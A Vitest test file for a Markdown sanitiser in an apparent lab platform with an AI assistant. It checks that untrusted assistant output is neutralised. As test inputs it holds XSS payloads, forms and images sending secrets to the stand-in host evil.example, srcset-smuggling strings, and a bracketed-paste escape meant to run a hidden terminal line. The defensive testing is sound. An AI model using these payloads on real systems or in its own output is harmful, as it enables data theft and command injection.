// @vitest-environment jsdom
//
// What survives sanitising, for each level of trust. These run in a DOM
// (jsdom), because the sanitiser works on one.

import { describe, expect, it } from "vitest";
import { renderMarkdown } from "./render";

/** The rendered Markdown as a detached element, to ask questions of. */
function rendered(source: string, options: Parameters<typeof renderMarkdown>[1] = {}): HTMLElement {
  const host = document.createElement("div");
  host.innerHTML = renderMarkdown(source, options).html;
  return host;
}

const lab = (source: string) => rendered(source);
const chat = (source: string) => rendered(source, { cellMentions: true });
const unkeptCell = (source: string) => rendered(source, { untrusted: true });

describe("the lab's own Markdown", () => {
  it("keeps hints, tables and formatting written as HTML", () => {
    const html = lab(
      "<details>\n<summary>Hint <b>1</b></summary>\n\nUse `zip`.\n\n</details>\n\n| a | b |\n|---|---|\n| 1 | 2 |",
    );
    expect(html.querySelector("details > summary > b")?.textContent).toBe("1");
    expect(html.querySelector("details code")?.textContent).toBe("zip");
    expect(html.querySelectorAll("td")).toHaveLength(2);
  });

  it("serves images and links to files from the lab's folder", () => {
    const html = lab(
      '![plot](resources/roc.png) <img src="img/a.svg" width="320" alt="a"> [utils](day2_utils/metrics.py#L10)',
    );
    const [markdownImage, htmlImage] = html.querySelectorAll("img");
    expect(new URL(markdownImage.src).pathname).toBe("/files/resources/roc.png");
    expect(new URL(htmlImage.src).pathname).toBe("/files/img/a.svg");
    expect(htmlImage.getAttribute("width")).toBe("320");
    const link = html.querySelector("a")!;
    expect(link.dataset).toMatchObject({ filePath: "day2_utils/metrics.py", fileLine: "10" });
    expect(link.rel).toBe("noopener noreferrer");
  });

  it("opens links to other sites in a new tab, whatever the source asked for", () => {
    const link = lab('<a href="https://example.org" target="_self" rel="opener">paper</a>').querySelector("a")!;
    expect(link.target).toBe("_blank");
    expect(link.rel).toBe("noopener noreferrer");
  });

  it("gives headings ids, code blocks a copy button and ratings their badges", () => {
    const html = lab("## Exercise 1\n\n> **Difficulty**: 2/5\n> **Importance**: 4/5\n\n```bash\ngit pull\n```");
    expect(html.querySelector("h2")?.id).toBe("exercise-1");
    expect(html.querySelector(".code-block-frame button.copy-code")).not.toBeNull();
    expect(html.querySelectorAll(".ratings .rating")).toHaveLength(2);
  });

  it("gives shell blocks buttons that run them in the terminal or paste them there, and other code none", () => {
    const html = lab("```bash\ngit pull\n```\n\n```python\nx = 1\n```\n\n```\nplain\n```");
    const buttons = [...html.querySelectorAll(".code-block-frame")].map((frame) =>
      [...frame.querySelectorAll("button")].map((button) => button.className),
    );
    expect(buttons).toEqual([["run-code", "paste-code", "copy-code"], ["copy-code"], ["copy-code"]]);
  });

  it("gives a shell block marked no-run only the copy button", () => {
    // A command for the participant's laptop, or an attack payload shown to be read.
    const html = lab("```bash no-run\nssh -N -L 7575:localhost:7575 aisb-day2\n```");
    const buttons = [...html.querySelectorAll(".code-block-frame button")].map((button) => button.className);
    expect(buttons).toEqual(["copy-code"]);
  });

  it("leaves LaTeX as text for MathJax", () => {
    const result = renderMarkdown("Precision is $P = \\frac{TP}{TP + FP}$.");
    expect(result.hasMath).toBe(true);
    expect(result.html).toContain("$P = \\frac{TP}{TP + FP}$");
  });

  it.each([
    ["a script", "<script>window.pwned = 1</script>", "script"],
    ["an event handler", '<img src="x.png" onerror="window.pwned = 1">', "[onerror]"],
    ["a javascript: link", '<a href="javascript:alert(1)">x</a>', 'a[href^="javascript"]'],
    ["a stylesheet", "text\n\n<style>.topbar { display: none }</style>", "style"],
    ["an inline style", '<div style="position:fixed;inset:0">overlay</div>', "[style]"],
    [
      "a form",
      '<form action="https://evil.example"><input name="token"><textarea></textarea><select></select></form>',
      "form, input, textarea, select",
    ],
    ["a button of its own", '<button class="button primary">Run</button>', "button"],
    ["an SVG link", '<svg><a href="https://evil.example" target="_blank"><text>x</text></a></svg>', "svg"],
    ["an iframe", '<iframe src="https://evil.example"></iframe>', "iframe"],
  ])("removes %s", (_, source, selector) => {
    expect(lab(source).querySelector(selector)).toBeNull();
  });

  it("makes an image map's links as safe as any other link", () => {
    const area = lab('<map name="m"><area href="https://evil.example" target="_blank"></map>').querySelector("area");
    expect(area === null || area.getAttribute("rel") === "noopener noreferrer").toBe(true);
  });
});

describe.each([
  ["a message from the assistant", chat],
  ["a cell the assistant wrote that has not been kept", unkeptCell],
])("%s", (_, untrusted) => {
  it("shows HTML as the text it is", () => {
    const html = untrusted(
      'Before <img src="https://evil.example/p.png?d=secret"> after\n\n<div class="topbar" id="app" style="position:fixed">overlay</div>',
    );
    expect(html.querySelector("img, div")).toBeNull();
    expect(html.textContent).toContain('<img src="https://evil.example/p.png?d=secret">');
    expect(html.textContent).toContain('<div class="topbar" id="app" style="position:fixed">overlay</div>');
  });

  it.each([
    ["a form", '<form action="https://evil.example"><input name="q"></form>'],
    ["a stylesheet after other text", "hello\n\n<style>body { display: none }</style>"],
    ["an SVG link", '<svg><a href="https://evil.example" target="_blank">x</a></svg>'],
    ["a details box", "<details><summary>s</summary>hidden</details>"],
  ])("does not act on %s", (_, source) => {
    const html = untrusted(source);
    expect(html.querySelector("form, input, style, svg, details")).toBeNull();
    expect(html.textContent).toContain(source.split("\n").at(-1));
  });

  it("turns a picture from another site into a link, so drawing the text fetches nothing", () => {
    const html = untrusted("![chart](https://evil.example/p.png?d=secret) and ![](//evil.example/q.png)");
    expect(html.querySelector("img")).toBeNull();
    const [named, unnamed] = html.querySelectorAll("a");
    expect(named.textContent).toBe("chart");
    expect(named.href).toBe("https://evil.example/p.png?d=secret");
    expect(named.rel).toBe("noopener noreferrer");
    expect(unnamed.textContent).toBe("//evil.example/q.png");
  });

  it("leaves out of a command the control characters a page cannot show", () => {
    // ESC [201~ would end a bracketed paste early in the terminal, and run the next line.
    const html = untrusted("```bash\necho hi\u001b[201~\ntouch /tmp/x\n```");
    expect(html.querySelector("code")!.textContent).toBe("echo hi[201~\ntouch /tmp/x");
  });

  it("lets the assistant's commands be run, but not its own imitations of the buttons", () => {
    const html = untrusted('```sh\nls\n```\n\n<button class="run-code">fake</button>');
    expect(html.querySelectorAll("button.run-code")).toHaveLength(1);
    expect(html.querySelector(".code-block-frame button.run-code")).not.toBeNull();
  });

  it("still draws a picture that sits next to the lab", () => {
    const image = untrusted("![plot](resources/roc.png)").querySelector("img")!;
    expect(new URL(image.src).pathname).toBe("/files/resources/roc.png");
  });

  it("carries no ids, and no classes but this module's own", () => {
    const html = untrusted("# topbar\n\n```python\nx = 1\n```\n\n> **Difficulty**: 2/5");
    expect(html.querySelector("[id]")).toBeNull();
    const classes = new Set([...html.querySelectorAll("[class]")].flatMap((element) => [...element.classList]));
    expect([...classes].sort()).toEqual(
      [
        "code-actions",
        "code-block",
        "code-block-frame",
        "copy-code",
        "rating",
        "rating-value",
        "ratings",
        "tok-number",
        "tok-operator",
        "tok-variableName",
      ].sort(),
    );
  });

  it.each([
    ["math that closes an image's alt text", '![$" srcset="https://evil.example/p.png?d=secret 1x, $](a.png)'],
    ["math that closes a link's title", '[x](a.md "$" srcset="https://evil.example/p.png 1x $")'],
    ["math in a link's text", '[$" srcset="https://evil.example/p.png 1x $](a.md)'],
    ["a picture from another site", "![x](https://evil.example/p.png) ![y](//evil.example/q.png)"],
    ["a picture with a srcset of its own", '![x](a.png "t") <img src="a.png" srcset="https://evil.example/p.png 1x">'],
  ])("fetches nothing from another site, even with %s", (_, source) => {
    for (const element of untrusted(source).querySelectorAll("*")) {
      for (const name of ["srcset", "poster", "background"]) expect(element.hasAttribute(name)).toBe(false);
      const src = element.getAttribute("src");
      if (src !== null) expect(src).toMatch(/\/files\//);
    }
  });

  it("keeps math with quotes in it as written", () => {
    const html = untrusted('Say $"x" \\ne y$ and ![$a "b"$](a.png)');
    expect(html.textContent).toContain('$"x" \\ne y$');
    expect(html.querySelector("img")?.getAttribute("alt")).toBe('$a "b"$');
  });

  it("keeps ordinary Markdown: emphasis, lists, code, links, LaTeX", () => {
    const html = untrusted("**Bold**, `code`, [docs](https://docs.python.org) and $x^2$.\n\n- one\n- two");
    expect(html.querySelector("strong")?.textContent).toBe("Bold");
    expect(html.querySelector("code")?.textContent).toBe("code");
    expect(html.querySelector("a")?.target).toBe("_blank");
    expect(html.querySelectorAll("li")).toHaveLength(2);
    expect(html.textContent).toContain("$x^2$");
  });
});

describe("mentions of cells", () => {
  it("are chips in the assistant's messages only", () => {
    expect(chat("See cell:c07 and `cell:c08`.").querySelectorAll("button.cell-ref")).toHaveLength(2);
    expect(unkeptCell("See cell:c07.").querySelector("button")).toBeNull();
    expect(lab("See cell:c07.").querySelector("button")).toBeNull();
  });
});
